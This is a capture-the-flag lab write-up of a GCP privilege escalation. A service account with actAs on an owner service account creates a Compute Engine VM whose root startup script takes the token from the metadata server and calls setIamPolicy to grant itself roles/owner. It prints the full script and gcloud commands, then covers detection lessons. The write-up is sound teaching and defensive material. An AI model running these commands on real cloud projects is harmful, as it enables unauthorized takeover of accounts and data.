# Solution: Compute Engine VM Create with actAs to Admin (SA Token via Metadata)

In GCP, a service account is not just an identity you log in as -- it is an identity you can *attach* to compute you create. When you launch a Compute Engine VM with a service account attached, every process on that VM can mint OAuth tokens for that service account by simply asking the instance metadata server. That is by design: it is how workloads authenticate to Google APIs without embedded keys. The catch is that the permission to attach a service account to a VM (`iam.serviceAccounts.actAs`) is a privilege-escalation primitive in disguise, exactly like AWS `iam:PassRole`. If you can attach a service account that is more powerful than you are, you can run code as that service account.

This lab pairs `iam.serviceAccounts.actAs` on a `roles/owner` service account with the Compute Engine VM-creation permissions. On their own each looks mundane; together they let a service account with no project roles promote itself to project owner. The twist that makes this attack self-contained is that we never need to steal the target's token. The token lives at the metadata endpoint, reachable only from inside the VM. Instead of exfiltrating it to an attacker endpoint, we run the privileged action -- an IAM policy mutation -- directly on the VM via a root startup script.

This pattern shows up in real environments wherever a "builder" or "deployer" identity has been handed broad Compute permissions plus an actAs binding on a powerful runtime service account, which is an extremely common Terraform/CI pattern.

## The Challenge

You start with credentials for `pl-prod-cmp001-start`, a service account that holds no project-level roles of its own beyond two minimal custom roles. The first custom role grants `iam.serviceAccounts.actAs` -- but only on one specific service account, `pl-prod-cmp001-target`, via an SA-scoped binding. The second grants the Compute Engine VM-create permissions at the project level: `compute.instances.create`, `compute.instances.setServiceAccount`, `compute.instances.setMetadata`, `compute.disks.create`, `compute.subnetworks.use`, and `compute.subnetworks.useExternalIp`.

The target, `pl-prod-cmp001-target`, holds `roles/owner` on the project. Your goal is to reach that `roles/owner` power and use it to read a CTF flag stored in Secret Manager as `pl-gcp-compute-001-flag`.

The demo impersonates the starting service account through a `roles/iam.serviceAccountTokenCreator` grant Terraform gave your deployer identity, so no static keys are involved.

## Reconnaissance

First, confirm who you are and that you genuinely lack privilege. Mint a token for the starting service account and verify it cannot read the flag:

```bash
gcloud auth print-access-token \
    --impersonate-service-account=pl-prod-cmp001-start@PROJECT_ID.iam.gserviceaccount.com

gcloud secrets versions access latest --secret=pl-gcp-compute-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp001-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

Now find your lever. Enumerate the project's service accounts and inspect their IAM policies to find one on which you hold `iam.serviceAccounts.actAs`:

```bash
gcloud iam service-accounts list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp001-start@PROJECT_ID.iam.gserviceaccount.com

gcloud iam service-accounts get-iam-policy pl-prod-cmp001-target@PROJECT_ID.iam.gserviceaccount.com \
    --impersonate-service-account=pl-prod-cmp001-start@PROJECT_ID.iam.gserviceaccount.com
```

The SA-scoped actAs binding is the tell. Note that this binding does *not* show up in `gcloud projects get-iam-policy` -- it lives on the target service account resource itself, which is exactly why CSPM tools that only model project-level policy miss it. Confirm the target is worth the effort by checking that it holds `roles/owner`:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner")'
```

## Exploitation

The plan: create a VM with `pl-prod-cmp001-target` attached and a root startup script that reads the target's token from the metadata endpoint and grants you `roles/owner`.

First, build the startup script. It runs as root at boot, reads the attached SA's OAuth token from the GCE metadata server, reads the current project IAM policy (so we preserve existing bindings), appends the starting SA to `roles/owner`, and writes the policy back via `setIamPolicy`:

```bash
cat > /tmp/startup.sh <<'EOF'
#!/bin/bash
set -e
exec > /var/log/pl-cmp001-setiam.log 2>&1
METADATA_URL="http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
PROJECT_ID="PROJECT_ID"
NEW_MEMBER="serviceAccount:pl-prod-cmp001-start@PROJECT_ID.iam.gserviceaccount.com"

# Read the attached target SA's token from the metadata endpoint
TOKEN=$(curl -s -H "Metadata-Flavor: Google" "$METADATA_URL" \
    | python3 -c "import sys,json;print(json.load(sys.stdin)['access_token'])")

# Read current policy, add starting_sa to roles/owner, write it back
CURRENT=$(curl -s -X POST -H "Authorization: Bearer $TOKEN" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/$PROJECT_ID:getIamPolicy")
BODY=$(echo "$CURRENT" | NEW_MEMBER="$NEW_MEMBER" python3 -c "
import sys,json,os
m=os.environ['NEW_MEMBER']; p=json.load(sys.stdin); b=p.setdefault('bindings',[])
for x in b:
    if x.get('role')=='roles/owner':
        x.setdefault('members',[]).append(m) if m not in x.get('members',[]) else None
        break
else:
    b.append({'role':'roles/owner','members':[m]})
print(json.dumps({'policy':p}))")
curl -s -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
    -d "$BODY" "https://cloudresourcemanager.googleapis.com/v1/projects/$PROJECT_ID:setIamPolicy"
EOF
```

The key insight is *why* the script runs on the VM rather than shipping the token back to you: the metadata endpoint is only reachable from inside the VM, and rather than building a callback channel to leak the token, we just perform the privileged `setIamPolicy` call in place. The token never leaves Google, so there is no exfiltration step for a defender to catch.

Now create the VM as the starting service account, attaching the target and installing the script. Give it `--scopes=cloud-platform` so the attached token is unrestricted:

```bash
gcloud compute instances create pl-cmp001-attack-vm \
    --zone=ZONE \
    --machine-type=e2-micro \
    --image-family=debian-12 --image-project=debian-cloud \
    --service-account=pl-prod-cmp001-target@PROJECT_ID.iam.gserviceaccount.com \
    --scopes=cloud-platform \
    --metadata-from-file=startup-script=/tmp/startup.sh \
    --impersonate-service-account=pl-prod-cmp001-start@PROJECT_ID.iam.gserviceaccount.com \
    --project=PROJECT_ID
```

Three different permission checks fire during this one call. `compute.instances.setServiceAccount` and `compute.instances.setMetadata` are evaluated synchronously against the create body -- omit either field's permission and `instances.insert` returns a 403 immediately. But `iam.serviceAccounts.actAs` is enforced *asynchronously*: the insert returns a `RUNNING` operation, and only when the zone operation completes does GCP reject it if actAs was missing. With the raw `compute.instances.insert` API you must therefore poll the zone operation to `DONE` and inspect it for an error -- the `--api-only` mode of the demo does exactly this. With `gcloud` the create command surfaces the failure for you.

## Verification

Wait for the VM to boot and the startup script to run (roughly 60-120 seconds), then confirm the IAM mutation landed by checking that the starting SA now appears in `roles/owner`:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner") | .members'
# Should include: "serviceAccount:pl-prod-cmp001-start@PROJECT_ID.iam.gserviceaccount.com"
```

If it has not appeared yet, give the VM more boot time, or SSH in and inspect the startup log at `/var/log/pl-cmp001-setiam.log` to confirm the `setIamPolicy` call succeeded.

## Capture the Flag

With the starting service account now holding `roles/owner`, read the flag using its own newly elevated credentials:

```bash
gcloud secrets versions access latest \
    --secret=pl-gcp-compute-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cmp001-start@PROJECT_ID.iam.gserviceaccount.com
```

Notice that this final read is done *as the starting service account*, not as the target and not with any stolen token. `roles/owner` natively includes `secretmanager.versions.access`, so once the on-VM `setIamPolicy` call added the starting SA to the owner binding, the starting SA could read any secret in the project with its own bearer token. The target SA's token was only ever used on the VM to perform the IAM mutation -- it never reached you, and you never needed it to.

## What Happened

A service account with no project roles promoted itself to project owner using nothing but a scoped `actAs` grant and the Compute Engine create permissions. By attaching the privileged target service account to a new VM and installing a root startup script, the attacker ran code as the target, reading its token from the metadata endpoint and calling `setIamPolicy` to add the starting account to `roles/owner`. The flag then fell out trivially.

The real-world lesson is that `iam.serviceAccounts.actAs` on a powerful service account is equivalent to holding that service account's permissions the moment it is paired with any "create compute" permission -- Compute Engine, Cloud Run, Cloud Functions, Cloud Build, or Cloud Scheduler. The SA-scoped actAs binding is invisible to project-policy scans, and because the token is consumed on the VM, there is no exfiltration event to alert on. The only reliable detection point is the IAM policy change itself: a `SetIamPolicy` adding a new `roles/owner` member, originating from a service account that a freshly created VM just attached.
